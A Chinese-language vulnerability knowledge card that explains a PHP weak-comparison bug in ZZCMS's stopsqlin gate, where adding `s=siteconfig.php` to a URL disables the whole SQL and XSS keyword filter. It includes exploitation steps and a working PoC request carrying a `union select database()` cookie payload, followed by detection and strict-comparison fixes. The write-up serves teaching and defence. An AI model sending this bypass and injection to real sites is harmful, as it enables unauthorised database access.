---
id: web-php-strpos-eq-zero-false-compare-waf-gate-bypass
title: PHP strpos()==0 与 false 弱比较：URL 只要含白名单词就反向关掉 WAF 总开关（ZZCMS stopsqlin）
type: scenario
domain: web
path: web/php
technique: strpos-eq-zero-false-compare-filter-gate-bypass
aliases:
- strpos 返回 false 等于 0
- WAF 总开关绕过
- s=siteconfig.php 绕过
- stopsqlin 绕过
- PHP 弱比较 过滤条件反转
tags:
- php
- filter-bypass
- waf
- weak-comparison
- strpos
- zzcms
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V858
  verified_at: '2026-11-16T11:18:49+08:00'
  notes: 已对照原文与图08/09/10/11核对：正常请求被拦（参数中含有非法字符 [select]，图08），图10 开关为 strpos($r_url,'siteconfig.php')==0 && strpos($r_url,'label')==0 && strpos($r_url,'template.php')==0 的 && 链，加 s=siteconfig.php 后整个过滤循环被跳过，图11 option 回显 zzcms 证明绕过生效；图09 stopsqlin 内部用 !==false，缺陷在外层开关弱比较，卡内表述准确。修正：示例中 strpos 下标 20→18，一句话结论的“任意位置”限定为非首位。dedup_review 成立：与首字节卡为相反误用方向（外层==0开关整体跳过 vs 内层 if(strpos) 真值判断 0 被当 false），dedup 判定 related/new。未验证点：PoC 未在本机复跑。
---

## 一句话结论

当代码用 `strpos($url, "白名单词") == 0` 这类宽松比较作为「是否执行全局过滤」的开关时，`strpos` 未找到返回布尔 `false`，而 `false == 0` 在 PHP 中为真——于是正常 URL 反而全部满足条件、过滤照常执行；攻击者只要让 URL 中任意非首位出现其中一个白名单词（如加 `&s=siteconfig.php`），对应 `strpos` 返回大于 0 的下标，`下标 == 0` 为假，整个 `&&` 条件不成立，后续对所有 GET/POST/COOKIE 的关键字过滤被整体跳过。

## 原理

- ZZCMS `inc/stopsqlin.php` 的过滤开关为：
  ```php
  $r_url = strtolower($_SERVER["REQUEST_URI"]);
  if (checksqlin == "Yes") {
      if (strpos($r_url, "siteconfig.php") == 0
          && strpos($r_url, "label") == 0
          && strpos($r_url, "template.php") == 0) {
          foreach ($_GET as $v) { stopsqlin($v); }
          foreach ($_POST as $v) { stopsqlin($v); }
          foreach ($_COOKIE as $v) { stopsqlin($v); }
          foreach ($_REQUEST as $v) { stopsqlin($v); }
      }
  }
  ```
- `strpos()` 的返回值有两种：命中返回非负下标（从 0 开始），未命中返回 `false`。`false == 0` 为真，所以对不含这三个词的普通 URL，三个 `strpos(...) == 0` 全部为真，`&&` 成立，过滤正常执行——这正是开发者没有意识到的「默认生效」来源。
- 一旦 URL 中出现任一白名单词且不是在位置 0（例如 `?do=add&s=siteconfig.php`），该 `strpos` 返回下标 > 0，`下标 == 0` 为假，`&&` 整体短路为假，过滤循环全部不执行；攻击者随即可以用 Cookie/GET/POST 传 `select`、`union` 等被禁关键字。
- 该缺陷是宽松比较用错：判断「是否以某串开头」应写 `strpos(...) === 0`，判断「是否包含」应写 `strpos(...) !== false`。用 `== 0` 把「未找到」(false) 与「在首位」(0) 混为一谈，同时让攻击者可以通过注入关键字把条件翻转为假。
- 与「被禁字符放第一位使 `if (strpos($input,$bad))` 返回 0 被判 falsy」是两种相反的误用方向：本卡是借助弱比较让**外层开关**失效，可一次性绕过整组黑名单。

## 触发条件

- 目标为 PHP 应用，过滤代码用 `strpos(...) == 0`（或 `== false`、`!= false` 等宽松比较）作为是否执行过滤的条件分支。
- `$r_url` 取自 `REQUEST_URI` 等攻击者可控路径，且条件中的白名单词可以出现在 URL 查询串里（不被框架重写丢弃）。
- 被跳过的过滤函数确实承担了安全职责（本例检查 `select|update|and|or|delete|insert|truncate|char|into|iframe|script|`）。

## 利用步骤

1. 阅读过滤代码，确认开关条件是 `strpos($url, 词) == 0` 的 `&&` 链，且 URL 来源为 `REQUEST_URI`。
2. 在请求 URL 中加入任一白名单词作为任意参数值，使该 `strpos` 返回非零下标，例如 `&s=siteconfig.php`。
3. 正常发送带危险关键字的请求（Cookie/GET/POST），确认不再出现过滤告警。
4. 继续执行原本被拦截的注入/XSS payload。

## PoC

正常请求会被拦截（原文响应）：

```text
参数中含有非法字符 [select] 系统不与处理
```

绕过请求（ZZCMS 201910 实测）：

```http
GET /zzcms/admin/ask.php?do=add&s=siteconfig.php HTTP/1.1
Host: target
Cookie: askbigclassid=-1 union select database(),2,3,4,5,6,7,8,9,10,11
```

跳过开关的等价演示：

```php
$url = strtolower($_SERVER["REQUEST_URI"]);
var_dump(strpos($url, "siteconfig.php") == 0);
// 常规 URL /ask.php?do=add: strpos 返回 false，false == 0 -> true（过滤生效）
// 加参数 /ask.php?do=add&s=siteconfig.php: strpos 返回 18，18 == 0 -> false（过滤被跳过）
```

## 变体与关联

- 关联：本卡用于 ZZCMS 注入的实战见 [[web-generic-sqli-zzcms-ask-cookie-union-option]]。
- 关联：相反方向（被禁字符放首位、`if (strpos(...))` 的 0 被判假）见 [[web-php-strpos-blacklist-first-byte-weak-compare-bypass]]。
- 变体：`strpos(...) == false` 与 `strpos(...) != false` 同样会把 0 与 false 混淆，可据此翻转「包含即拦截」或「包含即放行」的分支。
- 变体：`stripos`、`strstr`、`array_search` 等返回 0/false 二义性的函数存在同类误用面。

## 检测与防御

- 修复：用 `!== false`/`=== false`/`=== 0` 严格比较；过滤应无条件执行，不要用 URL 特征决定是否启用安全过滤。
- 检测：请求 URL 中出现与业务无关、恰好是过滤代码白名单词的参数（如 `s=siteconfig.php`）；同一来源在出现该参数后立即发送高关键字密度 payload 的行为链。
- 加固：WAF 规则不要依赖可被请求方影响的 URL 条件；对全部入口参数做服务端白名单校验。
